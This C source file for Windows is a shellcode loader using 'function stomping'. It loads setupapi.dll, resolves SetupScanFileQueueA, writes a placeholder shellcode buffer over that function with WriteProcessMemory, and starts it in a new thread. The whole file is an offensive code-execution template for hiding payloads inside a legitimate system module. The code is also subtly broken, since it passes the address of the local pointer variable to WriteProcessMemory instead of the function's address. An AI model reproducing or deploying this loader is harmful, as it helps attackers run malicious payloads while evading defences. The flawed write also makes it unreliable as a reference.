#include <stdio.h>

#include <Windows.h>
#define FUN_DLL "setupapi.dll"
#define FUN_FUNC "SetupScanFileQueueA"

BYTE shellcode[] = "YOUR SHELLCODE HERE";

BOOL ExecuteLocalFunctionStomping(BYTE* payload, SIZE_T payloadSize, LPVOID * pFunctionAddress) {
	HMODULE hStompModule = LoadLibraryA(FUN_DLL);
	if (hStompModule == NULL) {
		printf("Cannot load FUN_DLL\n");
		return FALSE;
	}
	*pFunctionAddress = GetProcAddress(hStompModule, FUN_FUNC);
	if (*pFunctionAddress == NULL) {
		printf("Cannot get FUN_FUNC Address\n");
		return FALSE;
	}
	printf("Write Payload to Address \n");
	if (!WriteProcessMemory(
		GetCurrentProcess(),
		pFunctionAddress,
		payload,
		payloadSize,
		NULL
	)) {
		printf("Write payload to function address failed !\n");
		return FALSE;
	}
	printf("Write Payload DONE !\n");
	return TRUE;
}


int main() {
	LPVOID functionAddress = NULL;
	SIZE_T payloadSize = sizeof(shellcode);
	if (!ExecuteLocalFunctionStomping(shellcode, payloadSize, &functionAddress)) {
		printf("Inject failed !\n");
		return 1;
	}
	HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)functionAddress, NULL, 0, NULL);
	if (hThread == NULL) {
		printf("CreateThread Failed !\n");
		return 1;
	}
	WaitForSingleObject(hThread, INFINITE);
}